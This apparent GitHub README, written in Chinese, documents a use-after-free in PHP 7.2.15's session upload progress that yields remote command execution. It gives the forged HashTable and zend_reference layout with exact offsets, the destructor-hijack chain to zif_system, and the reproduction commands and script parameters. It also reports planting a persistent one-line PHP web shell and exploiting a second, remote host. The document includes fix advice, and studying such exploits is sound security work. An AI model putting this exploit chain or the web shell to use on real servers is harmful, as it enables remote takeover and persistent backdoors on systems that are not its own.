# PHP2Shell — PHP 7.2.15 x86 ZTS (Win32) 会话上传进度 OOM UAF → RCE 复现

[![release](https://img.shields.io/github/v/release/helloyangy/php2shell-php7215-lab)](https://github.com/helloyangy/php2shell-php7215-lab/releases/tag/v1.0.0)
[![license](https://img.shields.io/github/license/helloyangy/php2shell-php7215-lab)](LICENSE)

> 本地实验复现记录，仅用于自有实验环境的安全研究。目标为早已 EOL 的 PHP 7.2.15 Win32 构建。

## 2026-12-20 更新：128M 纯 HTTP 复现（无调试器）

- **状态**：本地 `[OK]`。Apache 2.4.66 Win32 + PHP 7.2.15 x86 ZTS，`memory_limit=128M`、`PHPSESSID`、`/test.php`、htdocs 根 `.htaccess` 设 `output_buffering 0` / `implicit_flush 1`。
- **链路**：A1 OOM → B1 纯 HTTP `Set-Cookie` 越界读（反解 `php7ts` 基址与 `A2_H`）→ A2 65 MB 大字段 OOM → B2 4000 × 175 B carrier → `zif_system` → `php_exec_ex`。
- **结果**：无调试器纯 HTTP 命令执行；写入并驻留 27 B 调度器 `htdocs/z.php`（`<?php $_GET[0]($_GET[1]);?>`），`http://127.0.0.1:8080/z.php?0=system&1=whoami` 在 Apache 重启后仍可执行。
- **脚本**：`win/e94_chain.py --use-leak-h --no-debugger`；配置生成 `win/setup_replica_config.py` + `win/apache_2466.conf.template`；调用辅助 `win/shell_call.py`。依赖：`win/a1_tune.py`、`win/a1_dbg.py`、`win/run_b1.py`、`win/old_exact_ref38.py`、`win/remote_shape.py`。
- **详细文档**：`docs/PURE_HTTP_SHELL_2026-12-20.md`（环境、参数、反解公式、复现步骤、证据、失败模式）；`docs/FINDINGS_2026-12-20.md`、`docs/STATUS_2026-12-20.md`、`docs/EXPERIMENT_LEDGER.md`。
- **边界**：以上为本地同构建靶场；旧远端 `10.1.175.238:80` 在 2026-12-20 16:01 UTC TCP 超时（见下方 2026-12-21 更新：新远端 `100.64.0.6` 已复现成功）。
- **注意**：下面第 1–9 节记录的是更早的 **4M/8M** 方案（`/cons/trig.php`、8000 个 A 的 `session.name`、调试器解析地址），与本节 128M 纯 HTTP 路线的参数不同，不要混用。

## 2026-12-21 更新：远端 100.64.0.6 纯 HTTP 复现成功

- **状态 `[OK]`**：远端 `EQ59@100.64.0.6`（Windows 11 x64，`DESKTOP-0NCA0IO`）用同一脚本 `win/e94_chain.py --no-debugger --use-leak-h` 纯 HTTP 取得命令执行；run `r4` 读回 `MARKER ...\rverify b'remote-ok\r\n'`，`r5`/`r6` 写出 27 B `htdocs/z.php`，`z.php?0=system&1=whoami` → `desktop-0nca0io\eq59`。
- **“本地通、远端不通”的根因**：本地 `remote_shape.start_httpd()` 的探活请求是 `GET /trig.php`，而本地 `htdocs/trig.php` = `<?php session_start(); echo "ok"; ?>`，等于每个 worker 在 A1 之前先跑一次 **session 预热请求**。远端 htdocs 当时没有 `trig.php`，探活 404、不执行 PHP，A1 成了该 worker 的第一次 session 请求；堆状态分叉后，B1 在 shutdown 阶段 `zend_ini_deactivate` 崩溃（`php7ts+0x49d07`，ini entry 指针 `0xffffffff`），Apache 重启 worker，B1 泄漏反解出的 `A2_H` 属于已死进程，A2/B2 全部落空。
- **修复**：把 38 B 的 `trig.php` 复制到远端 htdocs 根；之后 B1 后 worker PID 稳定（`pidprobe3` 8712→8712），泄漏恢复本地形态（`hits=86`、`ht_off=971136`），r4/r5/r6 连续三次成功。
- **已排除**：路径长度（远端搬到与本地等长路径仍崩）；环境变量数量（本地用远端 51 个变量启动仍存活）；`php7ts.dll` / `php.ini` SHA256 与本地相同，`.htaccess` 内容相同。
- **详细文档**：`docs/REMOTE_100_64_0_6_2026-12-21.md`；证据 `evidence/remote_r4_run.txt`、`remote_r5_run.txt`、`remote_r6_run.txt`、`remote_pidprobe2_before_trig.txt`、`remote_pidprobe3_after_trig.txt`。

## TL;DR

- **环境**：Apache 2.4.66 (Win32/VC15) + PHP 7.2.15 x86 ZTS（`php7ts.dll`，7,597,056 B），`ThreadsPerChild=1`
- **原语**：`session.upload_progress` + multipart 读取时 OOM bailout，留下悬垂的 `PS(http_session_vars)`（`chunk+0x969a8`）
- **回收**：第二次请求用 4000 × 175 B 字段（16 B 头 + 175 + NUL = **192 B，bin 13**）回收该块，在 `S = E8-0x98` 伪造 `zend_reference / HashTable / execute_data / zend_string`
- **触发**：`zend_reference_destroy → zval_ptr_dtor(array, rc 1→0) → zend_array_destroy(S) → zend_hash_destroy(S) → pDestructor=zif_system`
- **结果**：以 Apache worker 账户执行任意命令；**连续 5/5 成功**（chunk 基址每次不同也能命中）

```text
replica\t  -> desktop-0nca0io\eq59
replica\v  -> Microsoft Windows [版本 10.0.26300.10251]
replica\e  -> 8342 字节环境变量（set）
```

## 1. 实验环境

| 组件 | 版本/配置 |
|---|---|
| OS | Windows 10.0.26300 x64（WoW64 运行 32 位 Apache） |
| Web | Apache 2.4.66 Win32 VC15，`ThreadsPerChild 1` |
| PHP | 7.2.15 x86 ZTS，`php7ts.dll`，`ImageBase=0x72B50000`（本机实测） |
| 限制 | 全局 `memory_limit=4M`；`/cons` 覆盖为 `8M` |
| 会话 | `session.save_handler=files`；`session.name` 为 8000 个 `A` |
| 入口 | `/cons/trig.php`（最小 `session_start()` 页面即可） |

## 2. 成因

1. producer 请求按顺序发送：1001 个 filler → `session.name` 长度字段（值=合法 SID）→ `PHP_SESSION_UPLOAD_PROGRESS` → 小文件段（触发 `php_session_initialize`，`PS(http_session_vars)` 建立）→ 7,300,000 B 的 `big` 段。
2. 读取 multipart 时在 `size=2098791` 处 OOM bailout。请求结束，但 worker 存活，`PS(http_session_vars)` 成为悬垂指针，稳定落在 `chunk+0x969a8`（page 150 / off `0x9a8`）。
3. consumer 请求携带 4000 个 175 B 字段，Zend MM 的 192 B bin 正好回收 page 150 的 `chunk+0x96900` 块，数据起点 `S=chunk+0x96910`，`E8=S+0x98` 被伪 `zend_reference` 覆盖。
4. 请求 shutdown 销毁会话变量时沿引用链走到伪造对象，`pDestructor` 被换成 `zif_system`。

## 3. 伪造布局（175 B 值内）

| 偏移 | 字段 | 值 |
|---|---|---|
| `S+0x00` | `HashTable.gc.refcount` | 1 |
| `S+0x04` | `HashTable.gc.type` | 7（IS_ARRAY） |
| `S+0x08` | `u.flags` | `0x10`（HASH_FLAG_STATIC_KEYS） |
| `S+0x0C` | `nTableMask` | `0xFFFFFFF8` |
| `S+0x10` | `arData` | `S+0x30` |
| `S+0x14/0x18` | `nNumUsed / nNumOfElements` | 1 / 1（无空洞） |
| `S+0x1C` | `nTableSize` | 8 |
| `S+0x20/0x24` | `nInternalPointer / nNextFreeElement` | 0 / 0 |
| `S+0x28` | `pDestructor` | `zif_system = base+0x1C9050` |
| `S+0x4C` | `execute_data.This.u2.num_args` | 1 |
| `S+0x60` | arg1 `zval.value` | `S+0x70` |
| `S+0x68` | arg1 `zval.type_info` | 6（IS_STRING） |
| `S+0x70` | 伪 `zend_string` | rc=1, type=6, h=0, len=命令长度 |
| `S+0x80` | 命令字节 + NUL | 最长 23 B |
| `S+0x98` | 伪 `zend_reference` | rc=1, type=0x0A, val=`S`, type_info=0x1407 |

实测覆盖结果（debugger 日志）：

```text
E8mem=010000000a000000106969030000000007140000000000000100000006000000
E8map page=150 map=0x8000000d(SRUN bin=13)
```

## 4. 触发链

```text
session shutdown
  zval_ptr_dtor(PS(http_session_vars))
    _zval_dtor_func(IS_REFERENCE)            ; ref @ S+0x98
      i_zval_ptr_dtor(&ref->val)             ; array rc@S: 1 -> 0
        _zval_dtor_func(array)
          zend_array_destroy(S)
            zend_hash_destroy(S)             ; flags=0x10, nNumUsed==nNumOfElements
              ht->pDestructor(&bucket.val)   ; = zif_system(S+0x30)
                php_exec_ex(ED=S+0x30, rv, 1)
                  ZEND_NUM_ARGS  @ ED+0x1C = 1
                  arg1 zval      @ ED+0x30 -> zend_string @ S+0x70 -> data @ S+0x80
                    VCWD_POPEN("cmd /c ...")  ; 以 worker 账户执行
```

命令执行后，`zend_array_destroy` 对内部指针做 `pefree`，触发 `zend_mm_heap corrupted`，worker 在 `php7ts+0x11286` 退出；Apache 父进程自动拉起新子进程。

## 5. 稳定性（2026-12-14 实测 5/5）

| # | `main_chunk` | 命令 | 结果 |
|---|---|---|---|
| 1 | `0x04000000` | `whoami` | `desktop-0nca0io\eq59` |
| 2 | `0x03C00000` | `ver` | `Microsoft Windows [版本 10.0.26300.10251]` |
| 3 | `0x03600000` | `whoami` | `desktop-0nca0io\eq59` |
| 4 | `0x03E00000` | `set` | 8342 B 环境变量 |
| 5 | `0x03E00000` | `whoami` | `desktop-0nca0io\eq59` |

基线（旧载荷 `val=0x41414141`）在同环境稳定崩溃于 `php7ts+0x10E7B`、`info1=0x41414141`，不产生任何文件。

不变量：`E8=chunk+0x969a8`、page 150、`bin=13`、`ZIF=base+0x1C9050`；`chunk` 和 `base` 由 debugger 日志现场解析，不写死。

## 6. 复现步骤

目录约定（脚本中的 `$Root` 可改）：

```text
lab/
  replica/            # Apache24 + php 7.2.15 x86 ZTS 解压目录
  poc/
    s3g.ps1           # 最终利用驱动（producer + consumer + 结果检查）
    s3a_prod.ps1      # 仅 producer（校准用）
    dbg13.py          # WoW64 调试器（解析 chunk/E8/base、E8mem、页表）
    client.ps1        # chunked 客户端
    restart_apache2.ps1
```

1. 按第 1 节配置 `php.ini` / `httpd.conf`；
2. `pwsh -NoProfile -File .\poc\restart_apache2.ps1`（先改脚本里的 `$Root`）；
3. `pwsh -NoProfile -File .\poc\s3g.ps1 -Out s3g -N 4000 -VLen 175 -DbgSecs 40`；
4. 查看 `replica\t`；也可 `-Cmd 'cmd /c ver>..\v'` 换命令（≤23 B）。

> 脚本保留原始实验路径（`C:\Users\...\t238\replica`）。换机器时请修改 `$Root`，以及 `restart_apache2.ps1` 内的同名变量。

## 7. 限制与失败模式

- 一次请求只能执行一条命令，长度 ≤23 字节；命令执行后 worker 必崩（释放内部指针导致），这是行为的一部分；
- 需要 `ThreadsPerChild=1`、固定的 filler 数（1001）、字段长度（175）、值数量（4000）；改变堆形状会改变 `E8` 位置或 bin；
- 地址解析依赖 `dbg13.py`。无调试器盲打需要先用泄漏链取得 `chunk/base`（`chunk` 在 4 MB 粒度抖动，`base` 在本机构建恒为 `0x72B50000`）；
- 并发请求、其他 session、`max_input_vars` 调整都会扰动堆布局。

## 8. 修复建议

- 升级到仍受支持的 PHP 分支（7.2 已于 2020 年 EOL）；
- 不可信上传场景关闭 `session.upload_progress.*` 或限制 `max_input_vars`；
- 限制每个 worker 的 `memory_limit` 与请求体大小，隔离 mod_php worker；
- 对 `session_start()` 前后的异常路径做状态复位（该悬垂指针的根因是 OOM bailout 未清理会话全局）。

## 9. 目录

```text
README.md                 本文
docs/ANALYSIS.md          逐字段/逐指令分析（地址、结构体、反汇编）
docs/PURE_HTTP_SHELL_2026-12-20.md
                          128M 纯 HTTP 复现（2026-12-20，无调试器）
docs/FINDINGS_2026-12-20.md
                          2026-12-20 机制结论与边界
docs/STATUS_2026-12-20.md / docs/EXPERIMENT_LEDGER.md
                          当日状态与实验总账
poc/                      实际脚本与 diff
win/                      2026-12-20 纯 HTTP 驱动、配置模板与 setup/shell 辅助脚本
evidence/VERIFICATION.md  BASELINE / MODIFIED / ROLLBACK 记录
evidence/carrier-175B.bin 175 字节载荷样本
LICENSE                   MIT
SECURITY.md               披露与使用边界
```

## 10. 参考

- PHP 7.2.15 源码：`ext/session/session.c`、`main/rfc1867.c`、`Zend/zend_variables.c`、`Zend/zend_hash.c`
- `zif_system` = `php7ts.dll + 0x1C9050`；`_zval_dtor_func` = `+0x10D70`；`php_exec_ex` = `+0x1C9BE0`
